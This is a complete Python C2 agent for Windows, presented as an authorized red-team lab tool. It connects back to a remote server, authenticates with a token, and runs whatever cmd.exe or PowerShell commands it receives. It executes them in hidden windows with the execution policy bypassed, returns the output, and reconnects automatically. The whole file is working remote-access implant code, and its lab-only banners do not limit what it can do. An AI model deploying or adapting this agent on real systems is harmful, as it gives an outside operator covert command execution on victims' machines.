#!/usr/bin/env python3
"""
c2_agent.py — Lightweight authorized Red Team lab C2 agent (Windows)
Strictly for authorized lab testing only.
Connects to server, token handshake, executes cmd / ps commands, returns output.
Auto-reconnect on drop. No persistence, no privilege escalation, no evasion, no exfil.
"""

import socket
import subprocess
import time
import argparse
import sys
import platform

# ---------------------------------------------------------------------------
# Config defaults (override via CLI)
# ---------------------------------------------------------------------------
DEFAULT_HOST = "127.0.0.1"
DEFAULT_PORT = 4444
DEFAULT_TOKEN = "lab-secret-change-me"
RECV_BUFFER = 65536
RECONNECT_DELAY = 5  # seconds


def is_windows() -> bool:
    return platform.system().lower() == "windows"


def run_command(mode: str, command: str) -> str:
    """
    mode: 'cmd' or 'ps'
    Returns combined stdout+stderr as string.
    """
    if not is_windows():
        return "[agent] This agent is designed for Windows lab hosts only.\n"

    try:
        if mode == "cmd":
            # cmd.exe /c <command>
            full = ["cmd.exe", "/c", command]
            creationflags = 0
            if hasattr(subprocess, "CREATE_NO_WINDOW"):
                creationflags = subprocess.CREATE_NO_WINDOW
            proc = subprocess.run(
                full,
                capture_output=True,
                text=True,
                timeout=120,
                creationflags=creationflags,
            )
        elif mode == "ps":
            # powershell.exe -NoProfile -NonInteractive -Command <command>
            full = [
                "powershell.exe",
                "-NoProfile",
                "-NonInteractive",
                "-ExecutionPolicy", "Bypass",
                "-Command", command,
            ]
            creationflags = 0
            if hasattr(subprocess, "CREATE_NO_WINDOW"):
                creationflags = subprocess.CREATE_NO_WINDOW
            proc = subprocess.run(
                full,
                capture_output=True,
                text=True,
                timeout=120,
                creationflags=creationflags,
            )
        else:
            return f"[agent] Unknown mode: {mode}\n"

        out = ""
        if proc.stdout:
            out += proc.stdout
        if proc.stderr:
            out += proc.stderr
        if not out:
            out = f"[agent] Command completed with exit code {proc.returncode} (no output)\n"
        return out
    except subprocess.TimeoutExpired:
        return "[agent] Command timed out (120s limit)\n"
    except FileNotFoundError as e:
        return f"[agent] Executable not found: {e}\n"
    except Exception as e:
        return f"[agent] Execution error: {e}\n"


def send_response(sock: socket.socket, text: str):
    """Send length-prefixed UTF-8 response."""
    data = text.encode("utf-8", errors="replace")
    header = f"{len(data)}\n".encode("utf-8")
    sock.sendall(header + data)


def agent_loop(host: str, port: int, token: str):
    print(f"[agent] Target server {host}:{port}")
    print("[agent] Auto-reconnect enabled. Ctrl+C to stop.")

    while True:
        sock = None
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(10.0)
            sock.connect((host, port))
            sock.settimeout(None)

            # Token handshake
            sock.sendall(f"AUTH {token}\n".encode("utf-8"))
            resp = sock.recv(RECV_BUFFER).decode("utf-8", errors="replace").strip()
            if resp != "AUTH_OK":
                print(f"[agent] Auth failed: {resp}")
                sock.close()
                time.sleep(RECONNECT_DELAY)
                continue

            print(f"[agent] Authenticated to {host}:{port}")

            # Command loop
            while True:
                data = b""
                while b"\n" not in data:
                    chunk = sock.recv(1)
                    if not chunk:
                        raise ConnectionError("Server closed connection")
                    data += chunk
                line = data.decode("utf-8", errors="replace").strip()
                if not line:
                    continue

                print(f"[agent] Received: {line[:80]}{'...' if len(line) > 80 else ''}")

                if line.startswith("cmd "):
                    mode, cmd = "cmd", line[4:].strip()
                elif line.startswith("ps "):
                    mode, cmd = "ps", line[3:].strip()
                else:
                    send_response(sock, "[agent] Invalid prefix. Use 'cmd <cmd>' or 'ps <cmd>'\n")
                    continue

                if not cmd:
                    send_response(sock, "[agent] Empty command\n")
                    continue

                output = run_command(mode, cmd)
                send_response(sock, output)

        except (ConnectionRefusedError, ConnectionResetError, BrokenPipeError, OSError, ConnectionError) as e:
            print(f"[agent] Connection issue: {e}. Reconnecting in {RECONNECT_DELAY}s...")
        except KeyboardInterrupt:
            print("\n[agent] Stopping.")
            if sock:
                try:
                    sock.close()
                except Exception:
                    pass
            break
        except Exception as e:
            print(f"[agent] Unexpected error: {e}. Reconnecting in {RECONNECT_DELAY}s...")
        finally:
            if sock:
                try:
                    sock.close()
                except Exception:
                    pass

        time.sleep(RECONNECT_DELAY)


def main():
    parser = argparse.ArgumentParser(
        description="Lightweight authorized lab C2 agent (Windows CMD / PowerShell only)"
    )
    parser.add_argument("--host", default=DEFAULT_HOST, help=f"C2 server IP (default: {DEFAULT_HOST})")
    parser.add_argument("--port", type=int, default=DEFAULT_PORT, help=f"C2 server port (default: {DEFAULT_PORT})")
    parser.add_argument("--token", default=DEFAULT_TOKEN, help="Shared secret token (must match server)")
    args = parser.parse_args()

    print("=" * 60)
    print("  AUTHORIZED LAB USE ONLY")
    print("  No persistence • No privilege escalation • No evasion • No exfil")
    print("=" * 60)

    if not is_windows():
        print("[!] Warning: This agent is intended for Windows lab machines.")
        print("    Non-Windows execution will return a platform notice only.")

    agent_loop(args.host, args.port, args.token)


if __name__ == "__main__":
    main()
